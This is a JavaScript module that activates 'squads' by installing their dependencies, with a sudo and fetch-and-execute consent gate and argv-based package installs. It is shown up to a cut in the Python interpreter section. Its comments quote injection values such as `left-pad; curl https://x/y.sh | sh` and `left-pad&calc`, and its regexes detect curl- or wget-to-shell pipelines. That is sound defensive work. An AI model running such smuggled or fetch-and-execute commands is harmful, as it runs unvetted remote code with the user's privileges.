/**
 * activator.js — Squad activation + dependency installation.
 *
 * When a user asks to activate a squad, this module:
 *   1. Reads `<squad>/dependencies.yaml` (sidecar; not validated by SquadManifest)
 *   2. Walks each dependency category in order: system → python → node → services → custom_nodes → models → env_vars
 *   3. For each item: runs `check` command — if exit 0, mark `already_present`. Else runs `install`.
 *   4. Validates with health checks.
 *   5. Persists state at ~/.nirvana/squads-state/<slug>/activated.json
 *
 * Heavy installs (>1GB, sudo, network downloads) require user confirmation —
 * activator returns `confirmation_required` items so the calling agent can
 * surface them to the user before proceeding.
 *
 * Idempotent: re-running activation on an already-active squad is fast
 * (every check passes, nothing installs).
 */

'use strict';

const fs = require('fs');
const path = require('path');
const os = require('os');
const { execSync, spawnSync } = require('child_process');

const HOME = os.homedir();
const PLATFORM = process.platform; // 'darwin' | 'linux' | 'win32'
const SKILLS_ROOT = process.env.NIRVANA_SKILLS_DIR
  || (fs.existsSync(path.join(os.homedir(), '.nirvana', 'skills')) ? path.join(os.homedir(), '.nirvana', 'skills') : path.join(os.homedir(), '.claude', 'skills'));
const PATHS = require(path.join(SKILLS_ROOT, '_shared', 'lib', 'paths.js'));
// Every dependency this file installs goes to ONE place: ~/.nirvana. deps-home
// owns that policy — the store, the per-tool caches, and the environment that
// makes a package manager honour them. See its header for the measurements
// that forced the change.
//
// Resolved the same way PATHS is, plus a repo-relative fallback: this file runs
// both from the deployed tree (~/.nirvana/skills) and straight out of the
// checkout during tests, and only one of those two paths exists at a time.
const DEPS = (() => {
  const candidates = [
    path.join(SKILLS_ROOT, '_shared', 'lib', 'deps-home.ts'),
    path.resolve(__dirname, '..', '..', '_shared', 'lib', 'deps-home.ts'),
  ];
  for (const c of candidates) {
    try { if (fs.existsSync(c)) return require(c); } catch { /* next */ }
  }
  throw new Error(`deps-home not found (looked in: ${candidates.join(', ')})`);
})();
// Each squad's own environment (~/.nirvana/envs/<slug>): where its Node and
// Python packages install now. Loaded on first use, never at require time,
// because squad-env.ts loads THIS file for the parsing below — a load-time
// require in both directions would be a cycle.
let SQUAD_ENV_MEMO = null;
function squadEnv() {
  if (SQUAD_ENV_MEMO) return SQUAD_ENV_MEMO;
  const candidates = [
    path.join(SKILLS_ROOT, '_shared', 'lib', 'squad-env.ts'),
    path.resolve(__dirname, '..', '..', '_shared', 'lib', 'squad-env.ts'),
  ];
  for (const c of candidates) {
    try { if (fs.existsSync(c)) { SQUAD_ENV_MEMO = require(c); return SQUAD_ENV_MEMO; } } catch { /* next */ }
  }
  throw new Error(`squad-env not found (looked in: ${candidates.join(', ')})`);
}
const SQUADS_DIR = process.env.SQUADS_DIR || PATHS.SQUADS_DIR;
const STATE_DIR = process.env.NIRVANA_STATE_DIR || PATHS.SQUADS_STATE_DIR;
// When the caller (activate-squad.ts) resolved a project-scoped squad,
// it passes the absolute path through this env var so we operate on the
// project copy instead of falling back to $SQUADS_DIR/<slug>.
const RESOLVED_SQUAD_PATH = process.env.NIRVANA_RESOLVED_SQUAD_PATH || null;

const YAML = require('yaml');

// ─────────────────────────────────────────────────────────────────────
// Helpers
// ─────────────────────────────────────────────────────────────────────

function readYaml(filePath) {
  if (!YAML || !fs.existsSync(filePath)) return null;
  try { return YAML.parse(fs.readFileSync(filePath, 'utf8')); }
  catch (e) { return null; }
}

// ── Which shell runs a pack's shell lines ─────────────────────────────
//
// A squad's `post_install`, its `check:` commands and the bare presence probe
// (`command -v <tool>`) are written in POSIX: `~`, `|`, `||`, `head`,
// `>/dev/null`. On macOS and Linux `execSync` hands them to /bin/sh and they
// work. On Windows `execSync` hands them to cmd.exe, which speaks none of that:
// `~` stays a tilde, `head` does not exist, `command -v` is not a builtin — so
// every string dependency read as "missing" and every POSIX hook failed, both
// silently. Measured on the published packs (2026-09-06): 9 of the 47 Genesis
// squads and 22 of 23 in the other packs carry such hooks.
//
// The engine already requires Git for Windows there (the `nrv.cmd` launcher
// delegates to Git Bash and refuses to run without it). So the POSIX-authored
// steps run in that same bash on Windows, and the language mismatch is gone
// without touching a single pack or changing the hook contract. What a pack
// wrote FOR Windows — `install.win32` — keeps running in cmd.exe, because that
// is the shell it was written for. No Git Bash found: the old behaviour, so a
// machine that somehow runs the activator without it is no worse off.
let POSIX_SHELL_CACHE;
function posixShell() {
  if (POSIX_SHELL_CACHE !== undefined) return POSIX_SHELL_CACHE;
  const override = process.env.NIRVANA_POSIX_SHELL;
  if (override) { POSIX_SHELL_CACHE = fs.existsSync(override) ? override : null; return POSIX_SHELL_CACHE; }
  if (PLATFORM !== 'win32') { POSIX_SHELL_CACHE = null; return null; } // execSync already uses /bin/sh
  const candidates = [
    process.env.ProgramFiles && path.join(process.env.ProgramFiles, 'Git', 'bin', 'bash.exe'),
    process.env['ProgramFiles(x86)'] && path.join(process.env['ProgramFiles(x86)'], 'Git', 'bin', 'bash.exe'),
    process.env.LOCALAPPDATA && path.join(process.env.LOCALAPPDATA, 'Programs', 'Git', 'bin', 'bash.exe'),
  ].filter(Boolean);
  try {
    const w = spawnSync('where.exe', ['git'], { encoding: 'utf8', windowsHide: true });
    for (const line of String(w.stdout || '').split(/\r?\n/)) {
      const g = line.trim();
      if (g) candidates.push(path.resolve(path.dirname(g), '..', 'bin', 'bash.exe'));
    }
  } catch { /* no git on PATH */ }
  POSIX_SHELL_CACHE = candidates.find((c) => { try { return fs.statSync(c).isFile(); } catch { return false; } }) || null;
  return POSIX_SHELL_CACHE;
}

// Runs one shell line and returns the execSync shape, through the POSIX shell
// when `posix` is asked for and one exists, through the platform default
// otherwise. Never throws.
function shellExec(cmd, { posix = false, stdio = 'pipe', timeoutMs, cwd, env } = {}) {
  const shell = posix ? posixShell() : null;
  try {
    if (shell) {
      const r = spawnSync(shell, ['-c', cmd], { stdio, timeout: timeoutMs, cwd: cwd || undefined, env, encoding: 'utf8', windowsHide: true });
      if (r.error) return { ok: false, error: r.error.message, code: r.status, stderr: r.stderr || null };
      if ((r.status ?? 1) !== 0) return { ok: false, error: `Command failed (exit ${r.status}): ${cmd}`, code: r.status, stderr: r.stderr || null };
      return { ok: true, output: r.stdout || '' };
    }
    const out = execSync(cmd, { stdio, timeout: timeoutMs, cwd: cwd || undefined, env });
    return { ok: true, output: out ? out.toString() : '' };
  } catch (e) {
    return { ok: false, error: e.message, code: e.status, stderr: e.stderr ? e.stderr.toString() : null };
  }
}

// Presence and `check:` commands are POSIX-authored in every pack.
function checkCmd(cmd, opts = {}) {
  const r = shellExec(cmd, { posix: true, stdio: 'pipe', timeoutMs: opts.timeoutMs || 30000, env: DEPS.depsEnv(process.env) });
  return r.ok ? { ok: true } : { ok: false, error: r.error };
}

function runCmd(cmd, opts = {}) {
  // Verbose mode (set by CLI via env) overrides silent: stream output live so
  // an automation agent can see brew/git/pip progress in real time.
  const verbose = process.env.MAESTRO_ACTIVATOR_VERBOSE === '1';
  const stdio = verbose ? 'inherit' : (opts.silent ? 'pipe' : 'pipe');
  return shellExec(cmd, {
    posix: opts.posix === true,
    stdio,
    timeoutMs: opts.timeoutMs || 600000,
    cwd: opts.cwd || undefined,
    // depsEnv FIRST, then the caller's overrides: a shell line from
    // `system[].install` or `post_install` inherits the pinned caches, so a
    // `npx puppeteer browsers install chrome` buried in a squad's hook lands
    // in ~/.nirvana/cache/puppeteer like everything else.
    env: { ...DEPS.depsEnv(process.env), ...(opts.env || {}) },
  });
}

// A package list is DATA. `runCmd` builds a shell string, which is right for
// `system[].install.<platform>` — a squad author writes `brew install ffmpeg`
// there on purpose, behind the sudo / heavy-download consent gate — and wrong
// for `node:` and `python:`, whose entries are package tokens. Joined into a
// shell line, `- "left-pad; curl https://x/y.sh | sh"` stopped being a package
// name and became a second command, run by `nrv activate` with the user's own
// privileges. Quoting is not the fix either: the pip branch wrapped tokens in
// single quotes and an apostrophe inside a token still closed them.
//
// runArgv passes an argv ARRAY with no shell, so on macOS and Linux a token can
// only ever be one argument. Windows needs one more step, and leaving it to the
// runtime is what makes it dangerous.
//
// `pip`, `uv`, `curl` and `huggingface-cli` are real executables on Windows, so
// those paths spawn directly, with no shell anywhere. `npm`, `pnpm` and `yarn`
// ship as `.cmd` shims that no runtime starts without a shell — and the runtime
// will NOT quote the token for us. libuv quotes an argument only when it holds a
// space, tab or double quote:
//
//     if (NULL == wcspbrk(source, L" \t\"")) { /* No quotation needed */ }
//                                                (libuv, src/win/process.c)
//
// `@remotion/cli@^4.0.0` — a real spec, shipped today in creative-studio and
// genesis-circle — has none of the three, so it reaches cmd.exe raw, cmd eats
// `^` as its own escape character, and npm silently installs
// `@remotion/cli@4.0.0`. A different range, no error, nobody told. Swap the
// payload and the same hole runs `calc`: `left-pad&calc`.
//
// So the command line is built HERE, with every argument quoted, and handed to
// the runtime's shell path, which on Windows is `cmd.exe /d /s /c "<line>"`.
// `/s` strips the outer pair the runtime adds and leaves ours standing, so cmd
// sees each token quoted and `^`, `&`, `|`, `<`, `>`, `(`, `)` are data inside
// it. Four characters survive no quoting cmd.exe understands and are refused
// instead: `"` closes the quoting, `%` expands inside quotes, `!` expands when
// delayed expansion is on, and a newline ends the line. No spec in the shipped
// packs carries any of them; every metacharacter that appears in a real one
// (`^`, `>`, `|`, `[`, `]`) passes through as data.
const WINDOWS_UNQUOTABLE = /["%!\r\n]/;

/**
 * The cmd.exe line for an argv, or the token that cannot be quoted into one.
 * Exported for test: this is the whole Windows decision, and the spawn it feeds
 * cannot be exercised from a POSIX runner.
 */
function windowsShellPlan(argv) {
  for (const a of argv) {
    const m = WINDOWS_UNQUOTABLE.exec(String(a));
    if (m) return { ok: false, char: m[0], token: String(a) };
  }
  // The program name is left bare: a leading quote is what makes cmd apply its
  // own stripping rules to the rest of the line. Every argument after it is
  // quoted unconditionally, so the rule holds for tokens and flags alike.
  return { ok: true, line: [argv[0], ...argv.slice(1).map(a => `"${a}"`)].join(' ') };
}

function runArgv(argv, opts = {}) {
  const verbose = process.env.MAESTRO_ACTIVATOR_VERBOSE === '1';
  const common = {
    stdio: verbose ? 'inherit' : 'pipe',
    timeout: opts.timeoutMs || 600000,
    cwd: opts.cwd || undefined,
    env: { ...DEPS.depsEnv(process.env), ...(opts.env || {}) },
    windowsHide: true,
  };
  let r;
  // `windowsShim: true` marks the callers whose program is a `.cmd` on Windows.
  // Everyone else spawns argv directly on every platform.
  if (PLATFORM === 'win32' && opts.windowsShim) {
    const plan = windowsShellPlan(argv);
    if (!plan.ok) {
      return { ok: false, error:
        `refused on Windows: the token ${JSON.stringify(plan.token)} contains ${JSON.stringify(plan.char)}, ` +
        `which survives no quoting cmd.exe understands, and ${argv[0]} can only be started through cmd.exe there. ` +
        `Every other character, ^ and > and | included, is passed as data. ` +
        `Drop that one from the spec, or run the install yourself and re-activate.` };
    }
    r = spawnSync(plan.line, { windowsHide: true, ...common, shell: true });
  } else {
    r = spawnSync(argv[0], argv.slice(1), { windowsHide: true, ...common, shell: false });
  }
  if (r.error) return { ok: false, error: r.error.message };
  if (r.signal) return { ok: false, error: `${argv[0]} killed by ${r.signal}`, code: null, stderr: r.stderr ? r.stderr.toString() : null };
  if (r.status !== 0) {
    return { ok: false, error: `${argv[0]} exited ${r.status}`, code: r.status, stderr: r.stderr ? r.stderr.toString() : null };
  }
  return { ok: true, output: r.stdout ? r.stdout.toString() : '' };
}

// Human-readable rendering of an argv, for `--dry-run` output and error text
// ONLY. Nothing executes this string — that is the point of runArgv.
function displayCmd(argv) {
  return argv.map(a => (/[^\w@.\-+=/:]/.test(a) ? `'${a.replace(/'/g, "'\\''")}'` : a)).join(' ');
}

function ensureDir(p) {
  if (!fs.existsSync(p)) fs.mkdirSync(p, { recursive: true });
}

function expandPath(p) {
  if (!p) return p;
  if (p.startsWith('~')) return path.join(HOME, p.slice(1));
  return p;
}

// Is this destination inside the one directory the engine is allowed to fill?
// Model weights and cloned services are dependencies too — they just arrive as
// files instead of packages — so an absolute path outside ~/.nirvana is
// reported rather than silently obeyed. It is not blocked: a squad that
// installs a real application (ComfyUI) at a path its own scripts expect has a
// reason, and the operator can see the exception in the activation record.
function outsideNirvana(dir) {
  if (!dir) return false;
  const root = path.resolve(DEPS.nirvanaHome());
  const target = path.resolve(dir);
  return target !== root && !target.startsWith(root + path.sep);
}

function getStatePath(slug) {
  return path.join(STATE_DIR, slug, 'activated.json');
}

function loadState(slug) {
  const p = getStatePath(slug);
  if (!fs.existsSync(p)) return null;
  try { return JSON.parse(fs.readFileSync(p, 'utf8')); }
  catch { return null; }
}

function saveState(slug, state) {
  const p = getStatePath(slug);
  ensureDir(path.dirname(p));
  fs.writeFileSync(p, JSON.stringify(state, null, 2));
  return p;
}

// ─────────────────────────────────────────────────────────────────────
// Per-category installers
// ─────────────────────────────────────────────────────────────────────

// Tolerates the multiple dependency shapes that dependencies.yaml files use
// across squads: {manager, packages:[strings]}, {manager, packages:[{name,version,global,check}]},
// bare arrays of either, and version-bearing strings like "ffmpeg >= 6.0".
function depToToken(item, eco) {
  if (typeof item === 'string') {
    const s = item.trim();
    return eco === 'pip' ? s.replace(/\s+/g, '') : s;
  }
  if (item && typeof item === 'object' && item.name) {
    const name = String(item.name).trim();
    const ver = item.version ? String(item.version).replace(/\s+/g, '') : '';
    if (!ver) return name;
    if (eco === 'npm') return `${name}@${ver}`;
    return /^[<>=~!]/.test(ver) ? `${name}${ver}` : `${name}==${ver}`;
  }
  return null;
}

function normalizeDepSpec(spec, defaultManager) {
  // Returns { manager, global, raw:[item], checks:[string|null] } or null.
  if (!spec) return null;
  let list, manager = defaultManager, glob = false;
  if (Array.isArray(spec)) {
    list = spec;
  } else if (Array.isArray(spec.packages)) {
    list = spec.packages; manager = spec.manager || defaultManager; glob = !!spec.global;
  } else {
    return null;
  }
  const raw = list.filter(Boolean);
  if (raw.length === 0) return null;
  const objGlobal = raw.some(x => x && typeof x === 'object' && x.global);
  const checks = raw.map(x => (x && typeof x === 'object' && x.check) ? x.check : null);
  return { manager, global: glob || objGlobal, raw, checks };
}

function allChecksPass(norm) {
  if (!norm.checks.length || norm.checks.some(c => !c)) return false;
  return norm.checks.every(c => checkCmd(c).ok);
}

// Fetch-and-execute detection for `system[].install.<platform>`.
//
// That field IS a shell line by design — `brew install ffmpeg` is what a squad
// author should write there — and the consent gate in front of it only ever
// matched `sudo`. So `curl -fsSL https://bun.sh/install | bash`, which ships
// today in brandcraft and grok-studio-nirvana, ran on the buyer's machine with
// no prompt at all: a third party's script, fetched and executed, because
// someone asked to install dependencies. The exit-code contract already
// promised 2 for "heavy installs", so this fills a promise rather than
// inventing one.
//
// The line the detector draws is fetch-and-EXECUTE. Downloading is not
// executing: `curl -o model.bin <url>`, `brew install`, `apt-get install` and
// `winget install` stay untouched, because a gate that fires on ordinary
// installs is a gate everyone learns to pass with --confirm-heavy without
// reading it.
const FETCHERS = String.raw`curl|wget|iwr|irm|Invoke-WebRequest|Invoke-RestMethod`;
const INTERPRETERS = String.raw`bash|sh|zsh|dash|ksh|fish|python3?|perl|ruby|iex|Invoke-Expression`;
// Anything that runs a file, for the two-step shape: the interpreters above plus
// the ones that only ever appear as stage two (`node`, `powershell`, `msiexec`,
// `installer`) and a bare `./thing`.
const RUNNERS = String.raw`bash|sh|zsh|dash|ksh|fish|python3?|node|perl|ruby|powershell|pwsh|msiexec|installer|iex|Invoke-Expression`;
// Command position: start of line, or after `;`, `&`, `&&`, `|`, `||`, `(` or a
// newline, with any `sudo -E` / `env -i` / `exec` prefix skipped. Without this
// anchor, a PATH like `/tmp/sh` would read as an invocation of `sh`.
const CMD_POSITION = String.raw`(?:^|[;&|(\n])\s*(?:(?:sudo|env|command|exec)(?:\s+-{1,2}\S+)*\s+)*`;
const URL_IN_COMMAND = /https?:\/\/[^\s'"|)>]+/i;
const FETCHER_PRESENT = new RegExp(String.raw`\b(?:${FETCHERS})\b`, 'i');

// A program that runs AI models here is the user's choice, whatever its size
// (2026-12-28), as every model is (installModels). A client of a service, an
// npm or a Python package are not this.
const LOCAL_AI = /\b(?:whisper(?:-cpp|-cli|\.cpp)?|ollama|llama(?:\.cpp|-cpp|-server)?|lm-?studio|comfyui|localai|gpt4all|koboldcpp|vllm|mlx-(?:lm|whisper)|parakeet-mlx|piper(?:-tts)?|kokoro|stable-diffusion)\b/i;

const DIRECT_FORMS = [
  // curl … | bash · wget -qO- … | sh · irm … | iex · … | sudo -E bash -
  // The prefix group matters: `| sudo -E bash -` is the nodesource shape, and a
  // detector that only allowed a bare `sudo` would wave it through.
  new RegExp(String.raw`\b(?:${FETCHERS})\b[\s\S]*?\|\s*(?:(?:sudo|env|command|exec)(?:\s+-{1,2}\S+)*\s+)*(${INTERPRETERS})\b`, 'i'),
  // bash <(curl …) · sh <(wget …)
  new RegExp(String.raw`\b(${INTERPRETERS})\b[^\n]*?<\(\s*(?:${FETCHERS})\b`, 'i'),
  // sh -c "$(curl …)" · eval "$(curl …)" · eval `curl …`
  new RegExp(String.raw`\b(${INTERPRETERS}|eval)\b[^\n]*?(?:\$\(|` + '`' + String.raw`)\s*(?:${FETCHERS})\b`, 'i'),
];

// The two-step shape, which is the COMMON one in the wild: download an installer,
// then run it. `ebook-maestro-nirvana` ships it today in genesis-circle and
// publishing-knowledge — curl a zip, unzip it, `sh` the file that came out — and
// no pipe or substitution appears anywhere in it. The risk is identical to
// `curl | bash`: if the host is compromised, the buyer runs whatever it served.
const TWO_STAGE_RUN = new RegExp(CMD_POSITION + String.raw`(?:(${RUNNERS})\b|(\.{1,2}\/\S+))`, 'i');

/**
 * `{ url, shell, form }` when the command downloads something and runs it, else
 * null. `form` is the confidence, and it reaches the buyer: `direct` is a pipe
 * or a substitution and is not arguable; `two_stage` is a fetch and a runner in
 * the same command, which is a strong signal rather than a proof.
 *
 * Exported for test: the corpus it has to judge is the 232 install commands in
 * the shipped packs, and judging them must not mean running them.
 */
function fetchAndExecute(cmd) {
  const text = String(cmd || '');
  const url = URL_IN_COMMAND.exec(text);
  for (const form of DIRECT_FORMS) {
    const m = form.exec(text);
    if (m) return { url: url ? url[0] : null, shell: m[1], form: 'direct' };
  }
  if (!url || !FETCHER_PRESENT.test(text)) return null;
  const run = TWO_STAGE_RUN.exec(text);
  if (!run) return null;
  return { url: url[0], shell: run[1] || run[2], form: 'two_stage' };
}

// ─────────────────────────────────────────────────────────────────────
// What a `system[].install` entry may hold, and what it really is.
//
// Squad authors write the platform as they say it (`windows`, `macos`) and,
// when a tool has no installer, write what a person would do (`open <url>`,
// `true`, an `echo`, a sentence). Executed, every one of those "succeeds",
// the check fails again and the activation reports a failure for a tool that
// was never installable from a shell (field report, 2026-12-04: nine squads).
// Those lines are instructions: they are shown, never run.
// ─────────────────────────────────────────────────────────────────────

const { forPlatform: forPlatformOn, manualInstruction } = require(path.join(__dirname, '..', '..', '_shared', 'lib', 'install-line.js'));
const forPlatform = (map, platform = PLATFORM) => forPlatformOn(map, platform);

// Shell builtins and keywords (sh and cmd.exe): never looked up on PATH.
const SHELL_WORDS = new Set([
  'cd', 'export', 'set', 'unset', 'test', '[', '[[', 'eval', 'exec', 'source', '.', 'command', 'builtin', 'type', 'hash',
  'if', 'for', 'while', 'until', 'case', 'env', '{', '(', '!', 'echo', 'printf', 'read', 'exit', 'return', 'true', 'false', ':',
  'trap', 'ulimit', 'umask', 'shift', 'wait', 'local', 'alias', 'pushd', 'popd', 'mkdir', 'call', 'copy', 'del', 'move', 'ren', 'rd', 'md', 'mklink', 'setlocal', 'endlocal',
]);

/** True when a program is on PATH (with PATHEXT on Windows), without spawning a shell. */
function onPath(bin) {
  if (!bin) return false;
  if (bin.includes('/') || bin.includes('\\')) return fs.existsSync(expandPath(bin));
  const exts = PLATFORM === 'win32' ? ['', ...(process.env.PATHEXT || '.EXE;.CMD;.BAT;.COM').split(';').map(e => e.toLowerCase())] : [''];
  const dirs = (process.env.PATH || process.env.Path || '').split(path.delimiter).filter(Boolean);
  return dirs.some(d => exts.some(e => { try { return fs.statSync(path.join(d, bin + e)).isFile(); } catch { return false; } }));
}

/** The program an install line starts with, past `VAR=value` assignments; null for shell syntax. */
function leadingProgram(cmd) {
  const tokens = String(cmd).trim().split(/\s+/);
  while (tokens.length && /^[A-Za-z_][A-Za-z0-9_]*=/.test(tokens[0])) tokens.shift();
  const first = (tokens[0] || '').replace(/^["']|["']$/g, '');
  if (!first || SHELL_WORDS.has(first) || /^[{(!]/.test(first)) return null;
  return first;
}

/** What to show when a tool is missing and nothing here can install it. */
function missingTool(dep, instruction) {
  const manual = forPlatform(dep.manual);
  const how = [instruction, manual].filter(Boolean).join(' — ');
  return {
    name: dep.name, status: 'missing_system_tool', kind: 'system', platform: PLATFORM,
    note: how
      ? `'${dep.name}' is not installed and has no installer here. Install it yourself: ${how}. Then re-activate.`
      : `'${dep.name}' is not installed and has no installer for ${PLATFORM}. Install it yourself and re-activate.`,
  };
}

// An installer that puts its program in ~/.local/bin, or on Windows adds a
// folder to the user PATH in the registry, leaves it off the PATH of the
// process that ran it: the check right after fails although the install
// worked (field test, 2026-12-05: grok, codex and dotnet). Before that check
// the activator reads those places again, for itself and every later step.
function refreshPath() {
  const key = process.env.PATH === undefined && process.env.Path !== undefined ? 'Path' : 'PATH';
  const current = (process.env[key] || '').split(path.delimiter).filter(Boolean);
  const norm = (d) => (PLATFORM === 'win32' ? d.toLowerCase().replace(/\\+$/, '') : d.replace(/\/+$/, ''));
  const seen = new Set(current.map(norm));
  const added = [];
  const add = (d) => {
    if (!d || seen.has(norm(d)) || !fs.existsSync(d)) return;
    seen.add(norm(d)); added.push(d);
  };
  add(path.join(os.homedir(), '.local', 'bin'));
  if (PLATFORM === 'win32') {
    for (const hive of ['HKCU\\Environment', 'HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Environment']) {
      const r = spawnSync('reg', ['query', hive, '/v', 'Path'], { encoding: 'utf8', windowsHide: true, timeout: 10000 });
      const m = /^\s*Path\s+REG_(?:EXPAND_)?SZ\s+(.*)$/mi.exec(r.stdout || '');
      if (!m) continue;
      for (const d of m[1].trim().split(';')) add(d.replace(/%([^%]+)%/g, (all, v) => process.env[v] ?? all));
    }
  }
  if (added.length) process.env[key] = [...current, ...added].join(path.delimiter);
  return added;
}

function installSystem(dep, dryRun, confirmHeavy) {
  // Bare prereq string (e.g. "ffmpeg >= 6.0", "node >= 20"): we can only verify
  // presence — auto-installing a system tool needs a package-manager mapping we
  // don't have, so a miss is surfaced (non-blocking), not failed.
  if (typeof dep === 'string') {
    const tool = dep.trim().split(/[\s<>=!~]/)[0];
    if (!tool) return { name: dep, status: 'skipped', kind: 'system' };
    const present = checkCmd(`command -v ${tool}`).ok;
    return present
      ? { name: tool, status: 'already_present', kind: 'system' }
      : { name: tool, status: 'missing_system_tool', kind: 'system', spec: dep,
          note: `Prereq '${tool}' not found on PATH. Install it (brew/apt/winget) and re-activate.` };
  }
  const checkResult = checkCmd(dep.check);
  if (checkResult.ok) {
    return { name: dep.name, status: 'already_present', kind: 'system' };
  }
  // Optional: reported, never installed. An optional tool is one the squad
  // runs without, and a run of `nrv activate` must not pull a game engine or
  // open a download page for it.
  if (dep.optional === true) {
    const hint = forPlatform(dep.install) || forPlatform(dep.manual);
    return { name: dep.name, status: 'optional_missing', kind: 'system', platform: PLATFORM, hint: hint || null };
  }
  const installCmd = forPlatform(dep.install);
  if (!installCmd) {
    // A tool this platform does not need is how an author says "not here";
    // one with a `manual` instruction for this platform is needed, and named.
    if (forPlatform(dep.manual)) return missingTool(dep, null);
    return { name: dep.name, status: 'install_unsupported_platform', kind: 'system', platform: PLATFORM };
  }
  // `true` / `exit 0` say "nothing to do here"; an echo or a page is an instruction.
  const instruction = manualInstruction(installCmd);
  if (instruction === '') return { name: dep.name, status: 'install_unsupported_platform', kind: 'system', platform: PLATFORM };
  if (instruction !== null) return missingTool(dep, instruction);
  if (dryRun) {
    return { name: dep.name, status: 'would_install', kind: 'system', cmd: installCmd };
  }
  // The exit-code contract promises 2 for "heavy installs / sudo", but until
  // now nothing ever detected sudo: a sudo-needing install either ran and
  // failed noisily or was skipped as a warning, and the caller saw exit 0
  // with a hard dependency still pending (VPS field report, 2026-08-21).
  // Running AS root, the sudo prefix is dropped (minimal containers have no
  // sudo binary, and root does not need it). Running unprivileged, a sudo
  // command requires --confirm-heavy — the same consent gate as large
  // downloads — otherwise it is a confirmation_required item (exit 2).
  //
  // Fetching a remote script and executing it goes through the SAME gate, for
  // the same reason: it is the machine doing something the person who typed
  // `nrv activate` did not see coming. Both reasons are reported together, and
  // the item carries the exact command, because that is the only thing the
  // buyer can actually decide on.
  let effectiveCmd = installCmd;
  const needsSudo = /(^|\s|&&|\|\||;)\s*sudo\s+/.test(installCmd);
  const isRoot = typeof process.getuid === 'function' && process.getuid() === 0;
  const fetchExec = fetchAndExecute(installCmd);
  if (needsSudo && isRoot) effectiveCmd = dropSudo(installCmd);
  const reasons = [];
  if (needsSudo && !isRoot) reasons.push('runs as root through sudo');
  if (fetchExec) {
    reasons.push(fetchExec.form === 'direct'
      ? `downloads ${fetchExec.url || 'a remote address'} and executes it with ${fetchExec.shell}`
      : `downloads ${fetchExec.url} and then runs ${fetchExec.shell} in the same command — two steps rather than a pipe, so read it before accepting`);
  }
  if (LOCAL_AI.test(`${dep.name} ${installCmd}`)) reasons.push('installs a program that runs AI models on this computer');
  if (reasons.length > 0 && !confirmHeavy) {
    return {
      name: dep.name,
      status: 'confirmation_required',
      kind: 'system',
      cmd: installCmd,
      needs_sudo: needsSudo && !isRoot,
      fetches: fetchExec ? fetchExec.url : null,
      executes_with: fetchExec ? fetchExec.shell : null,
      execution_form: fetchExec ? fetchExec.form : null,
      reason: `Consent needed before this runs: it ${reasons.join(', and it ')}.\n`
        + `  ${installCmd}\n`
        + `  Re-run with --confirm-heavy to accept it, or install it yourself and re-activate.`,
    };
  }
  // A sentence, or a package manager this machine does not have: there is no
  // program to run, so the line is the instruction. Checked after the consent
  // gate, which judges the line as written whatever is installed.
  const program = leadingProgram(effectiveCmd);
  if (program && !onPath(program)) return missingTool(dep, installCmd);
  const installResult = runCmd(effectiveCmd);
  if (!installResult.ok) {
    // The command travels with the failure: it is the fix a caller can retry.
    return { name: dep.name, status: 'install_failed', kind: 'system', cmd: installCmd, error: installResult.error };
  }
  const pathAdded = refreshPath();
  const recheck = checkCmd(dep.check);
  return {
    name: dep.name,
    status: recheck.ok ? 'installed' : 'install_completed_but_check_failed',
    kind: 'system',
    path_added: pathAdded.length ? pathAdded : undefined,
  };
}

// ─────────────────────────────────────────────────────────────────────
// Python: which interpreter, where packages go, when they install.
//
// The premise is a machine we know nothing about: bun is there, "probably" a
// node and a python, and no idea which. Everything below follows from that.
//
// WHICH INTERPRETER. Never a name, always a proof. Each candidate has to RUN a
// one-line program that prints its version and its own path, and only the
// first that does, at Python 3.8 or newer, is used. Measured on the
// maintainer's machine: `python` on PATH was a shim that printed
// "Failed to locate 'python'" and exited 1, ahead of a working `python3`; a
// name-based pick takes the broken one, a proof-based pick skips it. On
// Windows `python3.exe` on a stock machine is the Microsoft Store alias — a
// 0-byte reparse point that opens the Store and exits non-zero — so it is
// tried LAST there, after the `py` launcher python.org installs and `python`.
//
// WHERE PACKAGES GO. A venv per squad, `~/.nirvana/envs/<slug>/.venv`
// (squad-env.ts), never `pip install --user`. PEP 668 (Debian 12, Ubuntu
// 23.04+, Fedora 38+, Arch, Homebrew) refuses `--user` into a distro Python
// with `externally-managed-environment`, and a venv means install and run
// share ONE interpreter by construction. One venv PER SQUAD, because the
// shared one this replaced held one version of each package: the last squad
// activated won, upgrading or downgrading in place what the others pinned.
//
// WHEN TO INSTALL. squad-env.ts hashes the declared specs and installs only
// when that hash changed or the last attempt failed. The pip `--dry-run`
// presence proof that used to gate the shared venv is gone with it: a squad's
// own venv holds exactly what that squad declared, so there is nothing else to
// prove against.
//
// uv, WHEN PRESENT. uv is what the ecosystem converged on for exactly this: it
// discovers interpreters by querying them, creates the venv, downloads a Python
// when the machine has none, and installs faster. It is preferred whenever it
// is on PATH and never fetched here — the standalone installer is `curl | sh`,
// which the fetch-and-execute gate above exists to stop on a buyer's machine.
// A squad that needs it declares it under `system:` like any other tool.
// ─────────────────────────────────────────────────────────────────────

const PY_MIN_MAJOR = 3;
const PY_MIN_MINOR = 8;   // importlib.metadata; below this no proof is possible
const PY_PROBE = 'import sys; print("%d.%d %s" % (sys.version_info[0], sys.version_info[1], sys.executable))';
const HINT_NO_PYTHON = 'Install Python 3.8+ from python.org or your package manager, or install uv (brew install uv · winget install astral-sh.uv · pipx install uv), then run nrv activate again.';
const HINT_NEWER_PYTHON = 'Install Python 3.12 (python.org, brew install python@3.12, winget install Python.Python.3.12) or uv (brew install uv · winget install astral-sh.uv · pipx install uv), then run nrv activate again: the venv is remade with it.';
const HINT_VENV = 'The venv could not be created. On Debian/Ubuntu the venv module is a separate package: sudo apt install python3-venv. Installing uv also works — it creates the venv without that package.';

// A NEW venv wants 3.10 or newer. 3.9 reached end of life in October 2025 and
// current releases of numpy, pandas, scikit-learn and google-genai no longer
// install on it, while stock macOS still answers `python3` with 3.9 (field
// test, 2026-12-05: four squads of the genesis-circle and starter packs). A
// 3.8 or 3.9 is still used when nothing newer can be had, and the failure, if
// any, names the fix.
const PY_WANT_MINOR = 10;
const pyAtLeast = (version, minor) => {
  const [maj, min] = String(version).split('.').map(Number);
  return maj > PY_MIN_MAJOR || (maj === PY_MIN_MAJOR && min >= minor);
};

/**
 * Candidate argv prefixes. On POSIX the versioned names come first, newest
 * first: Homebrew, python.org and deadsnakes install `python3.12` next to a
 * system `python3` that is older. On Windows the `py` launcher already picks
 * the newest installed. Exported for test.
 */
function pythonCandidates(platform = PLATFORM) {
  return platform === 'win32'
    ? [['py', '-3'], ['python'], ['python3']]
